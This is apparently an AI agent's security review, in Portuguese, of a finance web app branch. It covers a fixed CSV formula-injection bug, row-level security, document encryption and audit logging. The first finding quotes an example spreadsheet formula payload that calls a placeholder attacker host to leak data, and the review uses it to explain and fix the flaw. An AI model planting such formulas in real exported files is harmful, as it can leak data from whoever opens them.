# Revisão de segurança (A4)

Revisão do diff completo desta branch contra `main` (app/ Next.js+Drizzle+
Supabase, parser/ FastAPI, supabase/migrations/). Metodologia: identificação
de vulnerabilidades + verificação individual de cada achado contra uma
checklist de falso-positivo, reportando só o que sobrou com confiança alta.

## Achado corrigido

**CSV/formula injection no export pro contador** (`R5.7`,
`app/src/app/api/export/route.ts`) — severidade média. O CSV gerado em
`/api/export` escapava aspas mas não neutralizava um valor começando com
`= + - @` (gatilho de fórmula no Excel/Sheets/LibreOffice). O campo
`descricao` de um lançamento importado vem do texto cru do extrato
(`parser/bancos/generico.py`, texto de terceiro — quem manda um Pix/TED
controla a memo/descrição que aparece no extrato), e esse valor ia sem
alteração pro CSV. Um terceiro malicioso poderia mandar um pagamento com
descrição tipo `=HYPERLINK("http://evil.example/leak","clique")`; ao
importar o extrato e depois exportar o CSV pro contador, o Excel do
contador executaria a fórmula ao abrir o arquivo.

Corrigido extraindo o escape pra `app/src/lib/relatorios/csv.ts`
(`escaparCampoCsv`), que agora prefixa `'` quando o valor começa com
`= + - @` ou tab/CR, antes do escape de aspas de sempre. 6 testes novos em
`tests/unit/export_csv.test.ts` cobrindo cada gatilho.

## Verificado e OK (sem achado)

- **SQL injection**: toda query Drizzle usa `eq()`/`and()`/`sql` com
  template tags parametrizados — nenhuma concatenação de string crua.
- **IDOR entre tenants**: toda server action que recebe um id de outra
  tabela (`entidadeId`, `contaBancariaId`, `pessoaId`, `categoriaId`,
  `lancamentoId`, `conciliacaoId`) rebusca esse id filtrado por
  `(tenantId, id)` antes de usar — padrão `getX(tenantId, id)` consistente
  em `entidades/actions.ts`, `lancamentos/actions.ts`, `importar/actions.ts`,
  `classificacao/actions.ts`, `conciliacao/actions.ts`, e em todo
  `db/queries/*.ts`.
- **Auth bypass**: `requireUsuario()` + `middleware.ts` cobrem toda rota
  exceto `/login`; `tenantId` só vem da sessão Supabase autenticada, nunca
  de input do cliente.
- **XSS**: nenhum `dangerouslySetInnerHTML`/`eval`; todo conteúdo do usuário
  passa por JSX puro (auto-escapado pelo React).
- **Injeção de código/deserialização insegura**: `parser/` só usa
  `pdfplumber`/regex em bytes recebidos — sem subprocess, eval ou parsing
  de XML.
- **Regex a partir de input não confiável** no motor de classificação
  (`engine.ts`, `new RegExp(regra.padraoDescricao, "i")`): o único caminho
  do app pra popular `padraoDescricao` passa por `normalizar()`, que remove
  tudo que não é `\w`/espaço — não sobra metacaractere de regex pra injetar.

## R6 — segurança/LGPD, requisito por requisito

### R6.1 (RLS como defesa primária) — implementado, aprovado pelo dono do produto

Aprovado explicitamente pelo dono do produto ("Sim, aprovo — pode
implementar") depois da proposta abaixo ter sido documentada. Implementado
em `supabase/migrations/0002_rls_defesa_primaria.sql` (migration nova —
`0001_schema_inicial.sql` não foi editado, só complementado) +
`app/src/db/tenant.ts` + retrofit de todo `app/src/db/queries/*.ts`.

O que mudou:

- Role `app_runtime` (sem `SUPERUSER`/`BYPASSRLS`/`CREATEROLE`) — a conexão
  Drizzle de produção passa a usar essa role em vez de `postgres`. Sem essa
  troca operacional de `DATABASE_URL` (fora do versionamento, cada ambiente
  faz a sua — documentado na própria migration), RLS continua sendo
  bypassada pelo superuser como antes; a migration sozinha não muda nada em
  produção até essa troca acontecer.
- Policies `tenant_isolation_app_guc` adicionais (somam com OR às
  `tenant_isolation` de 0001, não substituem) baseadas em
  `current_setting('app.tenant_id', true)`, setada via `SET LOCAL` a cada
  transação por `withTenant()`/`withUsuario()` (`app/src/db/tenant.ts`).
  Toda função de `db/queries/*.ts` agora roda dentro de uma dessas —
  inclusive as que já tinham sua própria transação (`confirmarConciliacao`,
  `excluirDadosTenant`), adaptadas pra setar a GUC na MESMA transação em vez
  de aninhar uma segunda.
- Bootstrap: a primeira query de cada request (`requireUsuario()` resolvendo
  quem é o usuário logado) ainda não sabe o `tenantId` — só o `usuario_id`
  da sessão Supabase. Policy `self_lookup_app_guc` + GUC `app.usuario_id`
  separada resolvem isso sem abrir brecha.
- `conta_corrente_socios` (view) ganhou `security_invoker = true` — sem
  isso, a view roda com o privilégio de quem a criou (o superuser da
  migration), ignorando a RLS de quem está consultando, um jeito clássico
  de view furar RLS sem ninguém perceber.
- `tenants` não tinha RLS nenhuma em 0001 (lacuna pré-existente, não
  introduzida por esta migration) — fechada aqui (`enable row level
  security` + policy `self_app_guc`).
- **Bug real encontrado só na validação ao vivo contra Postgres de
  verdade** (não em teste mockado): as policies `tenant_isolation` de 0001
  fazem `using (tenant_id = (select tenant_id from usuarios where id =
  auth.uid()))` — inclusive a de `usuarios`, que faz esse subselect NA
  PRÓPRIA tabela que ela protege. Isso causa "infinite recursion detected
  in policy" em QUALQUER select que toque `usuarios` (direto ou via
  subselect de outra tabela), com qualquer role que não bypasse RLS — ou
  seja, o caminho `auth.uid()`/PostgREST original já estava quebrado desde
  0001, nunca tinha sido exercitado de verdade. Corrigido com uma função
  `tenant_id_do_usuario_logado()` `SECURITY DEFINER` (padrão recomendado
  pela própria Supabase pra esse caso) substituindo as 11 policies
  `tenant_isolation` originais dentro da migration 0002 (migration nova,
  não edição de 0001).
- Rotina operacional de expurgo de `log_acesso` (R6.5) precisa operar entre
  TODOS os tenants, não um só — não dá pra escopar com `app.tenant_id`.
  Em vez de dar `BYPASSRLS` geral pra alguma role (o que furaria RLS pra
  TODAS as tabelas se essa role vazasse ou um bug a usasse em outro
  lugar), criei `app_maintenance`: bypassa RLS mas só tem `GRANT` em
  `log_acesso` (nem `INSERT`). Usada só por
  `app/scripts/expurgo-log-acesso.ts`, nunca pelo caminho de request do
  app — `app/src/db/maintenance.ts`, via `DATABASE_URL_MANUTENCAO`
  (opcional; sem ela, cai pra `DATABASE_URL`).

**Validado ao vivo** contra um Postgres 16 descartável (0001 + 0002
aplicadas, roles de verdade, dados de 2 tenants): sem GUC setada, zero
linhas em toda tabela com RLS; GUC = tenant A, só linhas de A (inclusive
tentando ler o id de um lançamento de B diretamente — zero linhas, sem
vazar por id); GUC = valor sem tenant correspondente, zero linhas;
`self_lookup_app_guc` funcionando sem `app.tenant_id` setada. Rodei as
funções TypeScript reais de `db/queries/*.ts` (não só SQL cru) contra essa
role, incluindo `excluirDadosTenant`/`contarDadosTenant` e o caminho de
transação aninhada de `conciliacoes.ts` — isolamento confirmado em todos.
`app_maintenance` confirmado: bypassa RLS só em `log_acesso` (purga
cross-tenant corretamente), `permission denied` em qualquer outra tabela.

**Passo manual que ainda falta** (não dá pra fazer de dentro de uma
migration nem deste chat): em produção, rodar
`alter role app_runtime with password '...'` e
`alter role app_maintenance with password '...'` com senhas de verdade, e
trocar `DATABASE_URL` (e opcionalmente configurar `DATABASE_URL_MANUTENCAO`)
pra apontar pra elas em vez de `postgres`. Até essa troca, RLS continua
sendo só cinto-de-segurança, igual antes desta migration — quem decide se
RLS é a defesa que roda de fato é a role da connection string.

**`docs/SCHEMA.md` não foi tocado** — a regra "Nenhum agente altera este
arquivo" (linha 3) é mais forte que "só o dono do produto aprova", e vale
mesmo com aprovação verbal nesta conversa. O dono do produto precisa
atualizar esse arquivo manualmente pra documentar o role `app_runtime`/
`app_maintenance` e as policies `*_app_guc`/`tenant_id_do_usuario_logado()`.

### R6.2 (criptografia em repouso) — implementado

Aprovado pelo dono do produto junto com R6.1 ("Sim, aprovo — pode
implementar"). Implementado em `supabase/migrations/0003_criptografia_documento.sql`
(migration nova) + `app/src/lib/criptografia/documento.ts` +
`app/src/db/schema.ts` + retrofit de `db/queries/entidades.ts`,
`contrapartes.ts` e `lancamentos.ts`.

`documento` (CPF/CNPJ) em `entidades`/`contrapartes` é usado em
comparação EXATA de verdade (`findOrCreateContraparte` liga
`entidadePropriaId` quando o documento bate, e há `unique(tenant_id,
documento)` na migration original) — cifra não-determinística (a única
forma correta de cifrar em repouso) quebra esse match direto. Resolvido
com DUAS colunas por tabela em vez de uma:

- `documento_cifrado`: AES-256-GCM (autenticado — detecta adulteração),
  IV aleatório por valor, feito inteiramente em
  `app/src/lib/criptografia/documento.ts`. **A chave nunca entra numa
  migration nem em qualquer arquivo versionado** — vem de
  `DOCUMENTO_CIFRA_CHAVE` (env var, 32 bytes base64, ver
  `app/.env.example`). Decifrado só na camada de query, na leitura — o
  resto do app (`entidades/page.tsx`, formulários, `lib/classificacao/engine.ts`)
  continua trabalhando com `documento` em claro em memória, só o que
  fica gravado no Postgres é que muda.
- `documento_hash`: HMAC-SHA256 determinístico do mesmo valor, derivado
  da MESMA env var com label diferente (separação de domínio via HKDF) —
  usado só pra comparação exata (`findOrCreateContraparte`, auto-link com
  `entidades`) e pro `unique(tenant_id, documento_hash)` que substitui o
  antigo `unique(tenant_id, documento)`. Não dá pra voltar pro documento
  original a partir dele sozinho.

**Validado ao vivo** contra Postgres real (0001+0002+0003 aplicadas,
role `app_runtime`): `createEntidade` grava cifrado (confirmado por SQL
cru — o valor armazenado não contém o CPF em claro), `getEntidade`/
`listEntidades` decifram de volta corretamente, `findOrCreateContraparte`
acha a contraparte existente e faz o auto-link com a entidade própria
pelo hash (documento igual → mesmo registro reaproveitado; documento
diferente → registro novo, sem colisão), e o motor de classificação
(`engine.ts`) casa uma regra por `contraparte_documento` corretamente
porque a query decifra o valor antes de comparar — nenhuma mudança
precisou ser feita em `engine.ts` em si. `unique(tenant_id,
documento_hash)` rejeitou duplicata de verdade (`23505`), confirmando que
a constraint continua funcionando depois da troca de coluna.

**Limitação conhecida, documentada de propósito**: `regras_classificacao.contraparte_documento`
continua em claro — é um padrão que o usuário digita pra DEFINIR uma
regra, não um registro de documento real de alguém armazenado por conta
própria, e cifrar exigiria mudar o motor de matching pra comparar hash
em vez de string. Fora do escopo desta rodada; fica como possível
próximo passo se o dono do produto achar que vale a pena.

**`docs/SCHEMA.md` não foi tocado** (mesma regra de R6.1) — o dono do
produto precisa atualizar esse arquivo manualmente pra documentar
`documento_cifrado`/`documento_hash` no lugar de `documento` em
`entidades` e `contrapartes`.

### R6.3 (política de armazenamento do PDF) — política = não guardar

O PDF enviado em `/importar` **nunca é persistido**: vai só em memória
(`Buffer`, em `app/src/lib/importacao/importar.ts`) pro parser, e é
descartado assim que os lançamentos são extraídos. Só `arquivo_nome` e
`arquivo_hash` (não o conteúdo) ficam em `importacoes`. Essa é a política:
minimização de dados — o app não guarda o que não precisa guardar. Se no
futuro o produto decidir guardar o PDF original (auditoria, reprocessamento
sem pedir o arquivo nova vez pro usuário), aí sim essa decisão precisa de
uma política de retenção e um lugar seguro pra guardar (ex. Supabase
Storage com RLS própria), documentada aqui antes de implementar.

### R6.4 (log de acesso) — implementado

`log_acesso` (tabela já existente no schema, sem nenhum gravador até agora)
passou a ser escrita de verdade via `app/src/lib/auditoria/log.ts`
(`registrarAcesso()`), chamada em: login (`login/actions.ts`), criar
lançamento manual, importar extrato, confirmar classificação, confirmar/
rejeitar conciliação, e export CSV (o ponto mais importante — dado saindo
do sistema). IP vem de `x-forwarded-for`/`x-real-ip` quando há um proxy na
frente. Nunca derruba a ação principal se falhar (best-effort, erro só vai
pro console). Validado ao vivo contra Postgres real: as 3 ações de teste
gravaram certinho, inclusive com IP `null` fora de um contexto de request
HTTP (esperado rodando via script).

### R6.5 (retenção e expurgo) — implementado só pra log_acesso

Política de retenção por tipo de dado:

- **Dado financeiro** (`lancamentos`, `importacoes`, `conciliacoes`,
  `regras_classificacao`, etc.): **nunca expurgado automaticamente**. Tem
  retenção legal/contábil (registro fiscal brasileiro geralmente exige
  guardar por anos) — expurgo automático aqui seria o tipo de "feature" que
  vira problema jurídico. Qualquer exclusão desses dados só acontece via
  R6.6 (pedido explícito de exclusão do titular), nunca por rotina de
  limpeza.
- **`log_acesso`**: retenção padrão de 180 dias (configurável). Depois
  disso não tem valor de auditoria que justifique guardar, e é PII (IP +
  usuário) — quanto menos tempo guardado, menor a superfície.

Implementado em `app/src/db/queries/auditoria.ts`
(`expurgarLogAcessoAntesDe`) + `app/scripts/expurgo-log-acesso.ts`
(script, `RETENCAO_DIAS` configurável por env var, pensado pra rodar via
cron — este app não tem scheduler próprio). Validado ao vivo: com
`RETENCAO_DIAS=180` nada antigo o suficiente é apagado; forçando o cutoff
pra "agora", as linhas de teste foram apagadas corretamente.

### R6.6 (consentimento + direito de exclusão) — processo documentado + script

**Consentimento**: como o cadastro é fechado (`enable_signup = false`,
só 2 usuários, provisionados manualmente via `supabase/seed.sql`), não tem
um fluxo de "aceitar termos" de autoatendimento pra construir. O processo
é operacional: antes de provisionar o acesso de alguém, o dono do produto
explica o que o sistema guarda (todo o escopo de `docs/SCHEMA.md`) e como
(este documento) e só então cria o usuário. Guardar esse consentimento de
forma estruturada (ex. `aceito_em timestamptz` em `usuarios`) exigiria
mudar o schema — mesma trava de R6.1/R6.2, fica documentado aqui como
próximo passo caso o dono do produto queira formalizar.

**Direito de exclusão**: implementado como script administrativo, não
botão self-service — exclusão é irreversível e destrutiva o suficiente pra
não expor na UI (risco de clique acidental ou de alguém com a sessão
comprometida apagar tudo). `app/src/db/queries/exclusao.ts`
(`contarDadosTenant` pra dry-run, `excluirDadosTenant` transacional,
apagando em ordem que respeita toda FK da migration — nenhuma tabela tem
`ON DELETE CASCADE`) + `app/scripts/excluir-dados-tenant.ts` (exige
`--confirmar` explícito; sem ele só mostra a contagem). NÃO apaga a conta
em `auth.users` (Supabase Auth) — isso fica pra uma chamada separada
(`supabase.auth.admin.deleteUser`, documentada no cabeçalho do script),
fora do alcance de uma transação Postgres comum. Validado ao vivo contra
Postgres real: dry-run não apaga nada, `--confirmar` apaga as 6 linhas de
teste em cascata manual sem violar nenhuma FK, e a linha correspondente em
`auth.users` (stub) continua intacta como esperado.

### R7.2 (recorrentes) — nova tabela

`supabase/migrations/0004_recorrentes.sql` cria a tabela `recorrentes`
(mesmo padrão de RLS das demais: policy `tenant_isolation` +
`tenant_isolation_app_guc`, grant pro role `app_runtime`), fecha a FK de
`lancamentos.recorrente_id` (que existia solta desde 0001 — não tinha pra
onde apontar antes desta tabela existir) e adiciona o valor `'recorrente'`
ao enum `origem_lancamento`, pra distinguir na auditoria um lançamento
gerado automaticamente (`app/scripts/gerar-lancamentos-recorrentes.ts`) de
um digitado por alguém. Geração roda por tenant (não entre tenants) de
propósito: `app_maintenance` (a role com BYPASSRLS da R6.5) só tem GRANT
em `log_acesso`, e alargar esse bypass pra tabelas financeiras só pra
automatizar isso contradiria a razão de ela existir assim. Validado ao
vivo contra Postgres real: criar/listar/pausar recorrente, gerar o
lançamento do mês, rodar a geração de novo no mesmo mês sem duplicar, e
uma recorrente cujo dia ainda não chegou corretamente não gera nada.

**`docs/SCHEMA.md` não foi tocado** (mesma regra de R6.1/R6.2) — o dono do
produto precisa atualizar esse arquivo manualmente pra incluir a tabela
`recorrentes`, o valor `'recorrente'` em `origem_lancamento` e a FK de
`lancamentos.recorrente_id`.

### R7.2 (bot do Telegram) — colunas novas + policy de bootstrap

`supabase/migrations/0005_bot_telegram.sql` adiciona duas colunas em
`pessoas` (`entidade_padrao_id`, `conta_bancaria_padrao_id`) e a policy
`telegram_lookup_app_guc` (select, `telegram_chat_id = current_setting(
'app.telegram_chat_id', true)`), espelhando `self_lookup_app_guc`
(0002): o webhook só recebe um `chat_id` do Telegram, ainda não sabe o
`tenant_id` até achar qual pessoa é dona daquele chat — igual ao
bootstrap de login, que só sabe o `usuario_id` da sessão Supabase antes
de achar o tenant.

Duas decisões de design deliberadas, pelo princípio de "honestidade
sobre invenção" (ver topo deste documento):

- **Sem inferir entidade/conta por palavra-chave.** O bot legado (
  `legacy/telegram-bot/worker.js`) adivinhava "Conta" (Pessoal/Conjunta)
  por palavra na mensagem — não tem como portar isso pro schema novo
  (que exige `entidade_id`+`conta_bancaria_id`, não um texto livre) sem
  inventar uma regra que não existia antes. Em vez disso, cada pessoa
  tem uma entidade/conta padrão configurada explicitamente (tela
  Pessoas, `bot-pessoa-form.tsx`) — nunca adivinhada a partir do texto.
- **Bootstrap por GUC, não por tabela de sessão.** Mesma técnica de
  `self_lookup_app_guc`: `withTelegramChatId()` (`app/src/db/tenant.ts`)
  faz `set_config('app.telegram_chat_id', ...)` e a policy casa direto —
  sem precisar de uma tabela de sessão/token só pra essa rota.

Validado ao vivo contra Postgres real com `app_runtime` (RLS de verdade,
não superuser): `/id`, lançar despesa, lançar receita, dedup de mensagem
repetida no mesmo dia, chat não cadastrado, segredo do webhook errado
(403) — rodando o servidor Next de verdade e mandando POST pro endpoint,
não só chamando as funções de query isoladas.

### 0006 — bug real de RLS achado validando o bot ao vivo (GUC "envenenada")

Validando o bot do Telegram contra Postgres de verdade, achei um bug sério
e **pré-existente** (não introduzido por esta rodada): `current_setting(
'app.tenant_id', true)` só devolve `NULL` numa conexão que NUNCA deu
`SET`/`SET LOCAL` nessa GUC antes. O driver (`postgres.js`, por trás do
Drizzle) reusa conexões físicas entre `db.transaction()`s — então, numa
conexão que já serviu qualquer request tenant-scoped (ou seja, quase
qualquer conexão do pool, em produção), uma chamada de bootstrap
posterior na MESMA conexão (`withUsuario()` no login, ou o novo
`withTelegramChatId()` do bot) via `current_setting('app.tenant_id',
true)` não volta a `NULL` — volta a **string vazia `''`**. Toda policy
que fazia `current_setting(...)::uuid` sem guarda (14 ocorrências, em
0002 e 0004) quebrava com `invalid input syntax for type uuid: ""`
(22P02) em vez de avaliar `NULL`/false com segurança — e como múltiplas
policies PERMISSIVE se combinam com OR, bastava a policy "envenenada"
rodar antes da policy de bootstrap que teria casado certo pra derrubar a
query inteira.

Isso **já ameaçava o próprio login** (`self_lookup_app_guc`, de 0002,
já mergeado) de forma intermitente em produção, dependendo de qual
conexão do pool o request pegasse — só não tinha sido percebido porque
nenhuma validação anterior tinha encadeado um `withTenant()` antes de um
bootstrap na mesma conexão.

`supabase/migrations/0006_fix_cast_guc_vazia.sql` recria as 14 policies
afetadas (`self_lookup_app_guc`/`tenant_isolation_app_guc` em todas as
tabelas que têm, e `self_app_guc` em `tenants`) trocando o cast bruto por
`nullif(current_setting(...), '')::uuid` — converte a string vazia em
`NULL` antes de castar, e `NULL::uuid` nunca dá erro. Reproduzido e
confirmado ao vivo: sequência `bootstrap → withTenant → bootstrap de
novo na mesma conexão`, que quebrava antes da 0006, roda limpo depois (5
repetições seguidas, sem falha).

**Bug real número dois, achado na mesma rodada de validação**:
`registrarAcesso()` (`app/src/lib/auditoria/log.ts`, da R6.4) fazia
`db.insert()` direto, sem passar por `withTenant()` — nunca setava
`app.tenant_id`, e dependia só da policy antiga baseada em `auth.uid()`
(que só existe no caminho PostgREST; numa conexão direta via
`DATABASE_URL`, como é todo o resto deste app, `auth.uid()` nunca
resolve). Resultado: **todo** insert em `log_acesso`, de **todo** call
site (login, lançamentos, importação, exportação, conciliação,
classificação, recorrentes, bot) sempre violava RLS contra `app_runtime`
— só não dava pra perceber porque o `catch` da função engole o erro
silenciosamente (auditoria é best-effort, por design, pra uma falha de
log nunca derrubar a ação principal). Corrigido envolvendo o insert em
`withTenant()`, igual toda outra query tenant-scoped do app — sem
migration nova, é só código (`log.ts`). Confirmado ao vivo: antes da
correção, toda chamada de `registrarAcesso` no fluxo do bot gerava
`new row violates row-level security policy for table "log_acesso"` nos
logs do servidor (a ação principal seguia normalmente, mas a auditoria
ficava sempre vazia); depois da correção, a linha aparece certinho em
`log_acesso` em todo teste.

**`docs/SCHEMA.md` não foi tocado** (mesma regra de R6.1/R6.2) — o dono
do produto precisa atualizar esse arquivo manualmente pra incluir as
colunas `pessoas.entidade_padrao_id`/`pessoas.conta_bancaria_padrao_id`
(0005). A 0006 não muda nenhuma coluna/tabela, só reescreve o texto de
policies já documentadas — não deveria precisar de mudança no SCHEMA.md,
mas vale o dono conferir.

### R7.2 (metas + reserva de emergência) — três tabelas novas

`supabase/migrations/0007_metas_reserva.sql` cria `metas` (meta comum,
igual sempre foi no app legado: `valor_atual` guardado direto, ajustado
por "guardar"/"retirar", sem histórico) e `reservas_emergencia` +
`reserva_movimentos` (histórico de aporte/retirada com origem e local —
porta `legacy/reserva-emergencia-e-whatsapp.md` seção 2, já implementado
no app legado como as abas `Reserva`/`ReservaMovimentos`). Duas tabelas
separadas pra reserva (não uma `metas.tipo`) porque o comportamento é
bem diferente: o total da reserva é **calculado** a partir dos
movimentos, nunca guardado solto — é exatamente o problema que o
documento de design aponta no modelo antigo ("não existe histórico...
é só um número") e corrige. `reservas_emergencia` permite mais de uma
reserva por tenant (o documento de design deixava isso em aberto; o
próprio modelo que ele propõe, com `MetaID` linkando o movimento a uma
reserva, já responde que sim).

Mesmo padrão de RLS das demais tabelas desta sessão: `tenant_isolation`
+ `tenant_isolation_app_guc`, esta já escrita direto com a guarda
`nullif(...)::uuid` da 0006 (as tabelas desta 0007 nunca tiveram a
versão quebrada — só as que já existiam antes da 0006 precisaram do
fix).

`app/scripts/migrar-legado-xlsx.ts` (R7.1) ganhou a segunda parte que o
próprio cabeçalho dele já prometia: migra `Metas`/`Reserva`/
`ReservaMovimentos` do .xlsx real pras tabelas novas, casando `Pessoa`
(texto livre no legado) por nome com uma pessoa já migrada — sem match,
fica `null`, nunca inventa. Continua sem migrar `Recorrentes` (a tabela
já existe desde a prioridade 1, mas a migração de planilha pra ela
precisaria do mesmo tipo de mapa Conta/Pessoa→entidade/conta_bancaria
que `Lancamentos` exige, e isso ficou de fora desta rodada por escopo —
documentado no cabeçalho do script), nem `Orcamento`/`Investimentos`/
`Patrimonio`/`Cartoes` (sem tabela ainda).

Validado ao vivo contra Postgres real com `app_runtime`: criar/ajustar/
remover meta (incluindo travar em zero ao tentar retirar mais do que
tem), criar reserva, registrar aporte/retirada com origem/local/pessoa,
total calculado a partir dos movimentos, média de despesas dos últimos
3 meses fechados (excluindo corretamente o mês corrente — testado com
lançamentos de setembro/outubro/novembro somando certo e um lançamento
de dezembro, mês corrente na data do teste, ficando de fora). Também
validado `next build` de produção (rota `/metas` compila e gera página
sem erro) e o script de migração ponta a ponta com um .xlsx sintético
(descoberta → dry-run → confirmar → confirmar de novo pra provar
idempotência: segunda rodada não duplica nada).

**`docs/SCHEMA.md` não foi tocado** (mesma regra de R6.1/R6.2) — o dono
do produto precisa atualizar esse arquivo manualmente pra incluir as
tabelas `metas`, `reservas_emergencia` e `reserva_movimentos`.

### R7.2 (patrimônio) — última prioridade da lista, tabela + UI

`supabase/migrations/0008_patrimonio.sql` cria `patrimonio_itens` (bem
ou dívida avulso — imóvel, carro, financiamento, saldo em conta não
rastreado etc.), igual à aba `Patrimonio` do app legado. Mesmo padrão
de RLS, já com a guarda `nullif(...)::uuid` desde o nascimento.

**Duas lacunas estruturais honestas, documentadas em vez de inventadas**
(mesmo princípio de sempre neste documento — ver R7.1/categorias.Tipo):

- **Patrimônio líquido não inclui investimentos.** O app legado soma
  `state.investimentos` (aba `Investimentos`) no total de ativos; essa
  aba nunca virou tabela nesta sessão (nunca esteve na lista de
  prioridades do R7.2, nem no escopo aprovado). `calcularPatrimonio()`
  (`app/src/db/queries/patrimonio.ts`) soma só reserva + metas + itens
  cadastrados aqui — fica **honestamente menor** do que seria com
  investimentos, nunca aproxima nem inventa esse componente.
- **Fluxo de caixa projetado não inclui renda fixa por pessoa.** A
  fórmula original soma `Pessoas.SalarioFixo + Pessoas.RendaVariavel`;
  esses campos não têm equivalente no schema atual (gap já documentado
  no cabeçalho de `app/scripts/migrar-legado-xlsx.ts` desde o R7.1).
  `fluxoCaixaProjetado()` usa só dado real existente: recorrentes ativas
  (receita − despesa) − média de despesas dos últimos 3 meses fechados
  (reaproveita `mediaDespesasMensais()` de `queries/metas.ts`, R7.2
  prioridade 3). Também fica honestamente menor do que a estimativa
  original seria.

UI em `/patrimonio`: cards de ativos/dívidas/líquido, composição,
formulário pra adicionar bem/dívida, lista com remoção, e o indicador de
fluxo projetado — cada cálculo com o aviso de lacuna visível na própria
tela, não só no código.

Validado ao vivo contra Postgres real (`app_runtime`): patrimônio vazio
soma zero; com ativo+dívida+meta+reserva, ativos/dívidas/líquido batem
com a conta manual e a composição lista certo; fluxo projetado com
recorrentes de receita/despesa soma certo; remover item reflete na
lista. `next build` de produção confirma que a rota `/patrimonio`
compila sem erro.

**`docs/SCHEMA.md` não foi tocado** (mesma regra de R6.1/R6.2) — o dono
do produto precisa atualizar esse arquivo manualmente pra incluir a
tabela `patrimonio_itens`.

Com isso, as 4 prioridades do R7.2 na ordem combinada ("Sim, começar
agora, em ordem de importância": recorrentes → bot do Telegram → metas
+ reserva → patrimônio) estão implementadas e validadas ao vivo. R7.1
(migração do .xlsx real) segue pendente só da validação com o arquivo
real do usuário — o script já cobre todas as abas que hoje têm tabela
(Pessoas, Categorias, Lancamentos, Metas, Reserva, ReservaMovimentos);
Recorrentes, Orcamento, Investimentos, Patrimonio (planilha) e Cartoes
seguem fora do escopo da migração de planilha (ver cabeçalho do
script), mesmo as que já têm tabela no app (Recorrentes), por
exigirem o mesmo tipo de mapeamento manual Conta/Pessoa que
Lancamentos.

Nenhuma mudança de Status em `docs/REQUISITOS.md` foi feita a partir deste
documento — essa coluna é exclusiva do A3 (ver topo do arquivo).
